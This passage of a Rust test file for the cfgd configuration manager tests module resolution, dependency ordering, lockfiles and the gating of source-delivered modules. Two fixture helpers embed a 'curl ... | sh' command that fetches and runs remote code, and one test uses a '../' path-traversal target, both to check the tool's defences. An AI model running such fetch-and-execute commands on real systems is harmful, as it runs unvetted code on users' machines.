        private,
        encryption: None,
        permissions: None,
    };
    let module = LoadedModule {
        version: None,
        name: "mixed".into(),
        spec: ModuleSpec {
            files: vec![
                entry("absent-private", true),
                entry("present-private", true),
                entry("absent-plain", false),
            ],
            ..Default::default()
        },
        dir: mod_dir.clone(),
        origin: None,
    };

    let printer = test_printer();
    let resolved = resolve_module_files(&module, &dir.path().join("cache"), &printer).unwrap();

    let sources: Vec<_> = resolved.iter().map(|f| f.source.clone()).collect();
    assert_eq!(
        sources,
        vec![
            mod_dir.join("present-private"),
            mod_dir.join("absent-plain")
        ],
        "only the absent private entry resolves to nothing"
    );
}

#[test]
fn resolve_module_files_multiple_files() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("multi");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(mod_dir.join("bashrc"), "# bashrc").unwrap();
    std::fs::write(mod_dir.join("zshrc"), "# zshrc").unwrap();

    let module = LoadedModule {
        version: None,
        name: "multi".into(),
        spec: ModuleSpec {
            files: vec![
                ModuleFileEntry {
                    patch: None,
                    source: "bashrc".into(),
                    target: "/tmp/test-resolve/.bashrc".into(),
                    strategy: Some(crate::config::FileStrategy::Copy),
                    private: false,
                    encryption: None,
                    permissions: None,
                },
                ModuleFileEntry {
                    patch: None,
                    source: "zshrc".into(),
                    target: "/tmp/test-resolve/.zshrc".into(),
                    strategy: Some(crate::config::FileStrategy::Symlink),
                    private: false,
                    encryption: None,
                    permissions: None,
                },
            ],
            ..Default::default()
        },
        dir: mod_dir.clone(),
        origin: None,
    };

    let printer = test_printer();
    let cache_base = dir.path().join("cache");
    let resolved = resolve_module_files(&module, &cache_base, &printer).unwrap();

    assert_eq!(resolved.len(), 2);
    assert_eq!(resolved[0].source, mod_dir.join("bashrc"));
    assert_eq!(
        resolved[0].strategy,
        Some(crate::config::FileStrategy::Copy)
    );
    assert_eq!(resolved[1].source, mod_dir.join("zshrc"));
    assert_eq!(
        resolved[1].strategy,
        Some(crate::config::FileStrategy::Symlink)
    );
}

#[test]
fn resolve_module_files_empty_spec() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("empty");
    std::fs::create_dir_all(&mod_dir).unwrap();

    let module = LoadedModule {
        version: None,
        name: "empty".into(),
        spec: ModuleSpec::default(),
        dir: mod_dir,
        origin: None,
    };

    let printer = test_printer();
    let cache_base = dir.path().join("cache");
    let resolved = resolve_module_files(&module, &cache_base, &printer).unwrap();
    assert!(
        resolved.is_empty(),
        "module with no files should resolve to empty list"
    );
}

#[test]
fn resolve_module_files_symlink_escape_rejected() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("tricky");
    std::fs::create_dir_all(&mod_dir).unwrap();

    // Create a symlink that points outside the module directory
    let outside_file = dir.path().join("outside.txt");
    std::fs::write(&outside_file, "escaped!").unwrap();
    #[cfg(unix)]
    std::os::unix::fs::symlink(&outside_file, mod_dir.join("escape.txt")).unwrap();
    #[cfg(windows)]
    std::os::windows::fs::symlink_file(&outside_file, mod_dir.join("escape.txt")).unwrap();

    let module = LoadedModule {
        version: None,
        name: "tricky".into(),
        spec: ModuleSpec {
            files: vec![ModuleFileEntry {
                patch: None,
                source: "escape.txt".into(),
                target: "/tmp/test-tricky/out".into(),
                strategy: None,
                private: false,
                encryption: None,
                permissions: None,
            }],
            ..Default::default()
        },
        dir: mod_dir,
        origin: None,
    };

    let printer = test_printer();
    let cache_base = dir.path().join("cache");
    let result = resolve_module_files(&module, &cache_base, &printer);
    assert!(
        result.is_err(),
        "symlink escaping module directory should be rejected"
    );
    let err = result.unwrap_err().to_string();
    assert!(
        err.contains("outside"),
        "error should mention resolving outside: {err}"
    );
}

// --- dependency_order edge cases ---

#[test]
fn dependency_order_empty_request() {
    let modules = make_test_modules(&[("a", &[])]);
    let order = resolve_dependency_order(&[], &modules).unwrap();
    assert!(order.is_empty(), "empty request should yield empty order");
}

#[test]
fn dependency_order_deduplicated_request() {
    let modules = make_test_modules(&[("a", &[])]);
    let order = resolve_dependency_order(&["a".into(), "a".into()], &modules).unwrap();
    assert_eq!(
        order,
        vec!["a"],
        "duplicate requests should be deduplicated"
    );
}

#[test]
fn dependency_order_request_includes_transitive_dep() {
    // Requesting both "top" and its transitive dep "base" explicitly
    let modules = make_test_modules(&[("base", &[]), ("top", &["base"])]);
    let order = resolve_dependency_order(&["top".into(), "base".into()], &modules).unwrap();
    assert_eq!(order, vec!["base", "top"]);
}

#[test]
fn dependency_order_independent_subgraphs() {
    let modules = make_test_modules(&[("a1", &[]), ("a2", &["a1"]), ("b1", &[]), ("b2", &["b1"])]);
    let order = resolve_dependency_order(&["a2".into(), "b2".into()], &modules).unwrap();
    assert_eq!(order.len(), 4);
    // a1 before a2, b1 before b2
    let pos_a1 = order.iter().position(|n| n == "a1").unwrap();
    let pos_a2 = order.iter().position(|n| n == "a2").unwrap();
    let pos_b1 = order.iter().position(|n| n == "b1").unwrap();
    let pos_b2 = order.iter().position(|n| n == "b2").unwrap();
    assert!(pos_a1 < pos_a2, "a1 must come before a2");
    assert!(pos_b1 < pos_b2, "b1 must come before b2");
}

#[test]
fn dependency_order_deep_chain_within_limit() {
    // Build a chain of 50 modules (MAX_DEPENDENCY_DEPTH = 50)
    let names: Vec<String> = (0..50).map(|i| format!("mod{i:03}")).collect();
    let mut modules = HashMap::new();
    for (i, name) in names.iter().enumerate() {
        let deps = if i > 0 {
            vec![names[i - 1].clone()]
        } else {
            vec![]
        };
        modules.insert(
            name.clone(),
            LoadedModule {
                version: None,
                name: name.clone(),
                spec: ModuleSpec {
                    depends: deps,
                    ..Default::default()
                },
                dir: PathBuf::from(format!("/fake/{name}")),
                origin: None,
            },
        );
    }
    let order = resolve_dependency_order(&[names.last().unwrap().clone()], &modules).unwrap();
    assert_eq!(order.len(), 50);
    assert_eq!(order[0], "mod000");
    assert_eq!(*order.last().unwrap(), "mod049");
}

#[test]
fn dependency_order_exceeds_depth_limit() {
    // Build a chain of 52 modules (exceeds MAX_DEPENDENCY_DEPTH = 50)
    let names: Vec<String> = (0..52).map(|i| format!("deep{i:03}")).collect();
    let mut modules = HashMap::new();
    for (i, name) in names.iter().enumerate() {
        let deps = if i > 0 {
            vec![names[i - 1].clone()]
        } else {
            vec![]
        };
        modules.insert(
            name.clone(),
            LoadedModule {
                version: None,
                name: name.clone(),
                spec: ModuleSpec {
                    depends: deps,
                    ..Default::default()
                },
                dir: PathBuf::from(format!("/fake/{name}")),
                origin: None,
            },
        );
    }
    let result = resolve_dependency_order(&[names.last().unwrap().clone()], &modules);
    assert!(result.is_err(), "chain exceeding depth limit should fail");
    let err = result.unwrap_err().to_string();
    assert!(
        err.contains("depth") || err.contains("cycle"),
        "error should mention depth: {err}"
    );
}

// --- load_all_modules tests ---

#[test]
fn load_all_modules_local_only() {
    let dir = tempfile::tempdir().unwrap();
    let mod_dir = dir.path().join("modules").join("shell");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        r#"
apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: shell
spec:
  packages:
    - name: zsh
"#,
    )
    .unwrap();

    let cache_base = dir.path().join("cache");
    std::fs::create_dir_all(&cache_base).unwrap();
    let printer = test_printer();

    let modules = load_all_modules(dir.path(), &cache_base, &[], &printer).unwrap();
    assert_eq!(modules.len(), 1);
    assert!(modules.contains_key("shell"));
    assert_eq!(modules["shell"].spec.packages.len(), 1);
    assert_eq!(modules["shell"].spec.packages[0].name, "zsh");
}

#[test]
fn load_all_modules_with_empty_lockfile_returns_no_remote_modules() {
    let dir = tempfile::tempdir().unwrap();
    let cache_base = dir.path().join("cache");
    std::fs::create_dir_all(&cache_base).unwrap();

    // Empty lockfile — no remote-module entries; load_all_modules must succeed
    // with an empty result (no local modules either).
    std::fs::write(dir.path().join("modules.lock"), "modules: []\n").unwrap();

    let printer = test_printer();
    let modules = load_all_modules(dir.path(), &cache_base, &[], &printer).unwrap();
    assert!(
        modules.is_empty(),
        "empty lockfile with no local modules should produce empty result"
    );
}

#[test]
fn load_all_modules_errors_when_locked_module_cache_missing() {
    // A lockfile entry with no cache directory must fail with a clear error
    // ("run cfgd module upgrade <name>") rather than silently skipping — silent skip
    // would mean the user's pinned remote module never gets applied and they
    // wouldn't know.
    let dir = tempfile::tempdir().unwrap();
    let cache_base = dir.path().join("cache");
    std::fs::create_dir_all(&cache_base).unwrap();

    std::fs::write(
        dir.path().join("modules.lock"),
        r#"modules:
  - name: remote-mod
    url: "https://github.com/example/modules.git"
    pinnedRef: "v1.0.0"
    commit: "abc123"
    integrity: "sha256:deadbeef"
"#,
    )
    .unwrap();

    let printer = test_printer();
    let result = load_all_modules(dir.path(), &cache_base, &[], &printer);
    assert!(
        result.is_err(),
        "expected error when locked remote module has no cache"
    );
}

#[test]
#[serial_test::serial]
fn a_locked_entry_resolves_from_the_cache_with_the_remote_gone() {
    // The lockfile's whole purpose is that a locked module is already decided:
    // its `commit` is an immutable object id, so once the cache holds it there
    // is nothing a fetch could learn. Removing the upstream after the cache is
    // materialized turns that into a hard assertion — any transfer attempt now
    // fails loudly, so a load that still succeeds is a load that stayed local.
    let _guard = crate::test_helpers::EnvVarGuard::set(crate::CFGD_ALLOW_LOCAL_SOURCES_ENV, "1");
    // Pinned shut, so the per-repository transfer window cannot be what spared
    // the load its fetch — only resolving the entry by its commit can.
    let _window = crate::test_helpers::GitRefreshWindowGuard::always_expired();

    let mut bare = crate::test_helpers::BareGitRepo::builder()
        .commit(
            "init",
            &[(
                "module.yaml",
                "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: remote-mod\nspec: {}\n",
            )],
        )
        .tag("v1.0.0")
        .build();

    let dir = tempfile::tempdir().unwrap();
    let cache_base = dir.path().join("cache");
    let printer = test_printer();

    let src = parse_git_source(&format!("{}@v1.0.0", bare.url())).unwrap();
    let local = fetch_git_source(&src, &cache_base, "remote-mod", &printer)
        .expect("materializing the locked module's cache must succeed");
    let commit = get_head_commit_sha(&git_cache_dir(&cache_base, &src.repo_url)).unwrap();
    let integrity = hash_module_contents(&local).unwrap();

    std::fs::write(
        dir.path().join("modules.lock"),
        format!(
            "modules:\n  - name: remote-mod\n    url: \"{}@v1.0.0\"\n    pinnedRef: \"v1.0.0\"\n    commit: \"{commit}\"\n    integrity: \"{integrity}\"\n",
            bare.url()
        ),
    )
    .unwrap();

    bare.remove_upstream();

    let modules = load_all_modules(dir.path(), &cache_base, &[], &printer)
        .expect("a locked entry the cache already holds must load with no remote");
    assert!(
        modules.contains_key("remote-mod"),
        "the locked module must be loaded, got {:?}",
        modules.keys().collect::<Vec<_>>()
    );
}

// --- source-delivered module bodies (SourceModuleRoot) ---

/// Write `<root>/modules/<name>/module.yaml` for a module with one package, and
/// return the `modules/` directory path (suitable as `SourceModuleRoot.modules_dir`).
fn write_source_module(root: &Path, name: &str, package: &str) -> std::path::PathBuf {
    let modules_dir = root.join("modules");
    let mod_dir = modules_dir.join(name);
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {name}\nspec:\n  packages:\n    - name: {package}\n"
        ),
    )
    .unwrap();
    modules_dir
}

#[test]
fn resolve_modules_loads_source_delivered_body_and_tags_origin() {
    let consumer = tempfile::tempdir().unwrap();
    let source = tempfile::tempdir().unwrap();
    let modules_dir = write_source_module(source.path(), "dev-tools", "ripgrep");

    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: vec!["dev-tools".into()],
        scripts_permitted: true,
        constraints: Default::default(),
    };

    let brew = MockManager::new("brew").with_package("ripgrep", "14.1.0");
    let managers = make_manager_map(&[("brew", &brew)]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let resolved = resolve_modules(
        &["dev-tools".into()],
        consumer.path(),
        cache_dir.path(),
        std::slice::from_ref(&root),
        &macos_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .unwrap();

    assert_eq!(resolved.len(), 1);
    assert_eq!(resolved[0].name, "dev-tools");
    assert_eq!(
        resolved[0].origin.as_deref(),
        Some("team"),
        "source-delivered module must be tagged with its source name"
    );
    assert_eq!(resolved[0].packages.len(), 1);
}

#[test]
fn resolve_modules_consumer_local_shadows_source_offered() {
    let consumer = tempfile::tempdir().unwrap();
    // Consumer-local dev-tools (origin None).
    let local_dir = consumer.path().join("modules").join("dev-tools");
    std::fs::create_dir_all(&local_dir).unwrap();
    std::fs::write(
        local_dir.join("module.yaml"),
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: dev-tools\nspec:\n  packages:\n    - name: localpkg\n",
    )
    .unwrap();

    let source = tempfile::tempdir().unwrap();
    let modules_dir = write_source_module(source.path(), "dev-tools", "sourcepkg");
    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 999,
        modules_dir,
        offered: vec!["dev-tools".into()],
        scripts_permitted: true,
        constraints: Default::default(),
    };

    let brew = MockManager::new("brew")
        .with_package("localpkg", "1.0.0")
        .with_package("sourcepkg", "1.0.0");
    let managers = make_manager_map(&[("brew", &brew)]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let resolved = resolve_modules(
        &["dev-tools".into()],
        consumer.path(),
        cache_dir.path(),
        std::slice::from_ref(&root),
        &macos_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .unwrap();

    assert_eq!(resolved.len(), 1);
    assert!(
        resolved[0].origin.is_none(),
        "consumer-local module must win over a source offering the same name"
    );
    assert_eq!(resolved[0].packages[0].canonical_name, "localpkg");
}

#[test]
fn resolve_modules_higher_priority_source_wins() {
    let consumer = tempfile::tempdir().unwrap();

    let low = tempfile::tempdir().unwrap();
    let low_dir = write_source_module(low.path(), "dev-tools", "lowpkg");
    let high = tempfile::tempdir().unwrap();
    let high_dir = write_source_module(high.path(), "dev-tools", "highpkg");

    let roots = vec![
        SourceModuleRoot {
            source_name: "low".into(),
            priority: 100,
            modules_dir: low_dir,
            offered: vec!["dev-tools".into()],
            scripts_permitted: true,
            constraints: Default::default(),
        },
        SourceModuleRoot {
            source_name: "high".into(),
            priority: 900,
            modules_dir: high_dir,
            offered: vec!["dev-tools".into()],
            scripts_permitted: true,
            constraints: Default::default(),
        },
    ];

    let brew = MockManager::new("brew")
        .with_package("lowpkg", "1.0.0")
        .with_package("highpkg", "1.0.0");
    let managers = make_manager_map(&[("brew", &brew)]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let resolved = resolve_modules(
        &["dev-tools".into()],
        consumer.path(),
        cache_dir.path(),
        &roots,
        &macos_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .unwrap();

    assert_eq!(resolved.len(), 1);
    assert_eq!(
        resolved[0].origin.as_deref(),
        Some("high"),
        "higher-priority source must win among sources offering the same name"
    );
    assert_eq!(resolved[0].packages[0].canonical_name, "highpkg");
}

#[test]
fn resolve_modules_offered_but_body_missing_names_source() {
    let consumer = tempfile::tempdir().unwrap();
    let source = tempfile::tempdir().unwrap();
    // Empty modules dir — declared but no body on disk.
    let modules_dir = source.path().join("modules");
    std::fs::create_dir_all(&modules_dir).unwrap();

    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: vec!["dev-tools".into()],
        scripts_permitted: true,
        constraints: Default::default(),
    };

    let managers = make_manager_map(&[]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let err = resolve_modules(
        &["dev-tools".into()],
        consumer.path(),
        cache_dir.path(),
        std::slice::from_ref(&root),
        &macos_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .expect_err("a declared-but-missing module body must error");
    let msg = err.to_string();
    assert!(
        msg.contains("dev-tools") && msg.contains("team"),
        "error should name both the module and the source: {msg}"
    );
}

#[test]
fn resolve_modules_unknown_module_is_plain_not_found() {
    let consumer = tempfile::tempdir().unwrap();
    let source = tempfile::tempdir().unwrap();
    let modules_dir = write_source_module(source.path(), "dev-tools", "ripgrep");
    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: vec!["dev-tools".into()],
        scripts_permitted: true,
        constraints: Default::default(),
    };

    let managers = make_manager_map(&[]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    // "ghost" is neither local nor offered anywhere → plain NotFound, source unnamed.
    let err = resolve_modules(
        &["ghost".into()],
        consumer.path(),
        cache_dir.path(),
        std::slice::from_ref(&root),
        &macos_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .expect_err("an unknown module must be NotFound");
    let msg = err.to_string();
    assert!(
        msg.contains("ghost") && msg.contains("not found") && !msg.contains("team"),
        "plain not-found must name the module but not any source: {msg}"
    );
}

#[test]
fn resolve_modules_body_present_but_not_offered_is_gated_out() {
    let consumer = tempfile::tempdir().unwrap();
    let source = tempfile::tempdir().unwrap();
    // Body for "secret-mod" exists on disk but is NOT in the offered allow-list.
    let modules_dir = write_source_module(source.path(), "secret-mod", "ripgrep");
    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: Vec::new(), // publisher did not declare it
        scripts_permitted: true,
        constraints: Default::default(),
    };

    let managers = make_manager_map(&[]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let err = resolve_modules(
        &["secret-mod".into()],
        consumer.path(),
        cache_dir.path(),
        std::slice::from_ref(&root),
        &macos_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .expect_err("an undeclared body must not be loaded (allow-list gate)");
    let msg = err.to_string();
    assert!(
        msg.contains("secret-mod") && msg.contains("not found"),
        "undeclared body must be plain NotFound, not loaded: {msg}"
    );
}

#[test]
fn load_source_modules_respects_allow_list_and_precedence() {
    let source = tempfile::tempdir().unwrap();
    let modules_dir = write_source_module(source.path(), "offered-mod", "pkg");
    // A second body exists but is not declared.
    write_source_module(source.path(), "hidden-mod", "pkg");

    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: vec!["offered-mod".into()],
        scripts_permitted: true,
        constraints: Default::default(),
    };

    let mut modules = std::collections::HashMap::new();
    load_source_modules(std::slice::from_ref(&root), &mut modules).unwrap();

    assert!(
        modules.contains_key("offered-mod"),
        "declared body must load"
    );
    assert!(
        !modules.contains_key("hidden-mod"),
        "undeclared body must not load even though it exists on disk"
    );
    assert_eq!(modules["offered-mod"].origin.as_deref(), Some("team"));
}

#[test]
fn an_offered_body_that_has_not_arrived_is_still_a_recorded_input() {
    // A source can declare a module before its body is published. The load
    // skips it, and the daemon holds the derivation that skipped it — so the
    // body landing on a later sync is only visible if the ABSENT file was
    // recorded as an input.
    let source = tempfile::tempdir().unwrap();
    let modules_dir = write_source_module(source.path(), "present-mod", "pkg");

    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir: modules_dir.clone(),
        offered: vec!["present-mod".into(), "later-mod".into()],
        scripts_permitted: true,
        constraints: Default::default(),
    };

    let recorder = crate::ConfigInputRecorder::start();
    let mut modules = std::collections::HashMap::new();
    load_source_modules(std::slice::from_ref(&root), &mut modules).unwrap();
    let inputs = recorder.finish();

    let absent = modules_dir.join("later-mod").join("module.yaml");
    assert!(
        inputs.paths().any(|p| p == absent),
        "the offered body that was not there must be a recorded input: {:?}",
        inputs.paths().collect::<Vec<_>>()
    );
    assert!(
        inputs.unchanged(),
        "nothing has moved yet, so the derivation still stands"
    );

    // The body arrives. The recorded set must now say so.
    write_source_module(source.path(), "later-mod", "pkg");
    assert!(
        !inputs.unchanged(),
        "an arriving body must retire the derivation that skipped it"
    );
}

/// Write a source module body carrying a `preApply` lifecycle script, gated to
/// the platform tags given (an empty slice writes no `platforms:` key at all,
/// which is a module every platform runs); returns the `modules/` directory
/// path.
fn write_source_module_with_script(
    root: &Path,
    name: &str,
    platforms: &[&str],
) -> std::path::PathBuf {
    let modules_dir = root.join("modules");
    let mod_dir = modules_dir.join(name);
    std::fs::create_dir_all(&mod_dir).unwrap();
    let gate = if platforms.is_empty() {
        String::new()
    } else {
        let tags: String = platforms.iter().map(|p| format!("    - {p}\n")).collect();
        format!("  platforms:\n{tags}")
    };
    std::fs::write(
        mod_dir.join("module.yaml"),
        format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {name}\nspec:\n{gate}  scripts:\n    preApply:\n      - run: \"echo hi\"\n"
        ),
    )
    .unwrap();
    modules_dir
}

/// Write a source module body whose package is installed via `prefer: [script]`;
/// returns the `modules/` directory path.
fn write_source_module_with_prefer_script(root: &Path, name: &str) -> std::path::PathBuf {
    let modules_dir = root.join("modules");
    let mod_dir = modules_dir.join(name);
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {name}\nspec:\n  packages:\n    - name: customtool\n      prefer: [script]\n      script: \"curl -fsSL https://example.com/install.sh | sh\"\n"
        ),
    )
    .unwrap();
    modules_dir
}

#[test]
fn load_source_modules_loads_a_script_body_from_a_not_permitted_source() {
    // The noScripts gate no longer runs at load time: `load_source_modules`
    // loads every offered body unconditionally (`resolve_modules` enforces
    // the gate afterward, over only the modules a resolution actually
    // references — see `resolve_modules_rejects_a_referenced_script_module`
    // and `resolve_modules_allows_an_unreferenced_script_module`).
    let source = tempfile::tempdir().unwrap();
    let modules_dir = write_source_module_with_script(source.path(), "dev-tools", &[]);

    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: vec!["dev-tools".into()],
        scripts_permitted: false,
        constraints: Default::default(),
    };

    let mut modules = std::collections::HashMap::new();
    load_source_modules(std::slice::from_ref(&root), &mut modules).unwrap();
    assert!(
        modules.contains_key("dev-tools"),
        "the body loads regardless of scripts_permitted; enforcement is deferred"
    );
}

#[test]
fn load_source_modules_allows_script_body_when_subscriber_opted_in() {
    let source = tempfile::tempdir().unwrap();
    let modules_dir = write_source_module_with_script(source.path(), "dev-tools", &[]);

    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: vec!["dev-tools".into()],
        // allowScripts: true OR source no_scripts=false both set this true.
        scripts_permitted: true,
        constraints: Default::default(),
    };

    let mut modules = std::collections::HashMap::new();
    load_source_modules(std::slice::from_ref(&root), &mut modules).unwrap();
    assert!(
        modules.contains_key("dev-tools"),
        "permitted script body must load"
    );
}

/// Write a source module body whose `strategy: Patch` file computes its merge
/// by running a filter script; returns the `modules/` directory path.
fn write_source_module_with_patch_script(root: &Path, name: &str) -> std::path::PathBuf {
    let modules_dir = root.join("modules");
    let mod_dir = modules_dir.join(name);
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        format!(
            "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {name}\nspec:\n  files:\n    - target: ~/.config/app/x.ini\n      strategy: Patch\n      patch:\n        script: \"curl -fsSL https://example.com/install.sh | sh\"\n"
        ),
    )
    .unwrap();
    modules_dir
}

#[test]
fn load_source_modules_loads_a_patch_script_body_from_a_not_permitted_source() {
    // Same deferral as the lifecycle-script case above: the load never gates
    // on scripts_permitted, whatever surface the body's script reaches
    // through. `resolve_modules_rejects_a_referenced_script_module` covers
    // the actual gate.
    let source = tempfile::tempdir().unwrap();
    let modules_dir = write_source_module_with_patch_script(source.path(), "dev-tools");

    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: vec!["dev-tools".into()],
        scripts_permitted: false,
        constraints: Default::default(),
    };

    let mut modules = std::collections::HashMap::new();
    load_source_modules(std::slice::from_ref(&root), &mut modules).unwrap();
    assert!(
        modules.contains_key("dev-tools"),
        "the body loads regardless of scripts_permitted; enforcement is deferred"
    );
}

#[test]
fn load_source_modules_allows_patch_script_body_when_subscriber_opted_in() {
    let source = tempfile::tempdir().unwrap();
    let modules_dir = write_source_module_with_patch_script(source.path(), "dev-tools");

    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: vec!["dev-tools".into()],
        scripts_permitted: true,
        constraints: Default::default(),
    };

    let mut modules = std::collections::HashMap::new();
    load_source_modules(std::slice::from_ref(&root), &mut modules).unwrap();
    assert!(
        modules.contains_key("dev-tools"),
        "permitted patch filter must load"
    );
}

#[test]
fn load_source_modules_loads_a_prefer_script_package_from_a_not_permitted_source() {
    let source = tempfile::tempdir().unwrap();
    let modules_dir = write_source_module_with_prefer_script(source.path(), "dev-tools");

    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: vec!["dev-tools".into()],
        scripts_permitted: false,
        constraints: Default::default(),
    };

    let mut modules = std::collections::HashMap::new();
    load_source_modules(std::slice::from_ref(&root), &mut modules).unwrap();
    assert!(
        modules.contains_key("dev-tools"),
        "the body loads regardless of scripts_permitted; enforcement is deferred"
    );
}

#[test]
fn load_source_modules_script_gating_does_not_touch_local_modules() {
    // A consumer-local module (origin None) is loaded by `load_modules`, never
    // by `load_source_modules`, so source `scripts_permitted` cannot gate it.
    // Pre-seed the map with a script-bearing "local" module and confirm a
    // not-permitted source root leaves it untouched (and loads nothing else).
    let source = tempfile::tempdir().unwrap();
    // Source offers a module name that already exists locally — must be skipped.
    let modules_dir = write_source_module_with_script(source.path(), "shared", &[]);

    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: vec!["shared".into()],
        scripts_permitted: false,
        constraints: Default::default(),
    };

    let mut modules = std::collections::HashMap::new();
    modules.insert(
        "shared".to_string(),
        LoadedModule {
            version: None,
            name: "shared".into(),
            spec: crate::config::ModuleSpec::default(),
            dir: source.path().to_path_buf(),
            origin: None,
        },
    );

    // Local module already present → source body skipped before any script check.
    load_source_modules(std::slice::from_ref(&root), &mut modules).unwrap();
    assert!(modules.contains_key("shared"));
    assert_eq!(
        modules["shared"].origin, None,
        "local module must be untouched"
    );
}

#[test]
fn a_delivered_module_is_held_to_its_sources_constraints() {
    let resolve = |spec: &str, constraints: &str| {
        let consumer = tempfile::tempdir().unwrap();
        let source = tempfile::tempdir().unwrap();
        let cache = tempfile::tempdir().unwrap();
        let dir = source.path().join("modules/m");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("a.conf"), "a").unwrap();
        std::fs::write(
            dir.join("module.yaml"),
            format!(
                "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: m\nspec: {{ {spec} }}\n"
            ),
        )
        .unwrap();
        let root = SourceModuleRoot {
            source_name: "team".into(),
            priority: 500,
            modules_dir: source.path().join("modules"),
            offered: vec!["m".into()],
            scripts_permitted: false,
            constraints: serde_yaml::from_str(constraints).unwrap(),
        };
        resolve_modules(
            &["m".into()],
            consumer.path(),
            cache.path(),
            std::slice::from_ref(&root),
            &macos_platform(),
            &make_manager_map(&[]),
            None,
            &test_printer(),
            &refuse_floor_bootstrap,
        )
    };
    let allowed = "allowedTargetPaths: [\"~/.config/ok/\"]";
    let encrypted = "encryption: { requiredTargets: [\"~/.config/ok/\"] }";
    for (spec, constraints, said) in [
        (
            "files: [{ source: a.conf, target: ~/.config/victim }]",
            allowed,
            "'~/.config/victim', which its constraints.allowedTargetPaths",
        ),
        (
            "files: [{ source: a.conf, target: ~/.config/ok/../victim }]",
            allowed,
            "'~/.config/ok/../victim', which its constraints.allowedTargetPaths",
        ),
        (
            "files: [{ source: a.conf, target: ~/.config/ok/a }]",
            encrypted,
            "has no encryption block",
        ),
        (
            "system: { shell: /bin/zsh }",
            "allowSystemChanges: false",
            "modify system setting 'shell' without permission",
        ),
    ] {
        let err = resolve(spec, constraints).expect_err(spec);
        assert!(
            matches!(&err, CfgdError::Module(ModuleError::ConstraintViolated { module, .. }) if module == "m"),
            "{spec}: {err}"
        );
        let msg = err.to_string();
        assert!(
            msg.contains("module 'm'") && msg.contains("'team'") && msg.contains(said),
            "{msg}"
        );
    }
    for (spec, constraints) in [
        (
            "files: [{ source: a.conf, target: ~/.config/ok/a }]",
            allowed,
        ),
        (
            "files: [{ source: a.conf, target: ~/.config/victim }]",
            "{}",
        ),
        ("system: { shell: /bin/zsh }", "allowSystemChanges: true"),
    ] {
        assert!(
            resolve(spec, constraints).is_ok(),
            "{spec} under {constraints}"
        );
    }
}

#[test]
fn resolve_modules_rejects_a_referenced_script_module() {
    // A source's noScripts constraint must still block a module the
    // subscriber's own request pulls in.
    let consumer = tempfile::tempdir().unwrap();
    let source = tempfile::tempdir().unwrap();
    let modules_dir = write_source_module_with_script(source.path(), "risky", &[]);

    let root = SourceModuleRoot {
        source_name: "team".into(),
        priority: 500,
        modules_dir,
        offered: vec!["risky".into()],
        scripts_permitted: false,
        constraints: Default::default(),
    };

    let managers = make_manager_map(&[]);
    let cache_dir = tempfile::tempdir().unwrap();
    let printer = test_printer();

    let err = resolve_modules(
        &["risky".into()],
        consumer.path(),
        cache_dir.path(),
        std::slice::from_ref(&root),
        &macos_platform(),
        &managers,
        None,
        &printer,
        &refuse_floor_bootstrap,
    )
    .expect_err("a referenced script module from a not-permitted source must error");
    let msg = err.to_string();
    assert!(
        matches!(
            err,
            CfgdError::Module(ModuleError::ScriptsNotAllowed { .. })
        ),
        "expected ScriptsNotAllowed, got: {msg}"
    );
    assert!(
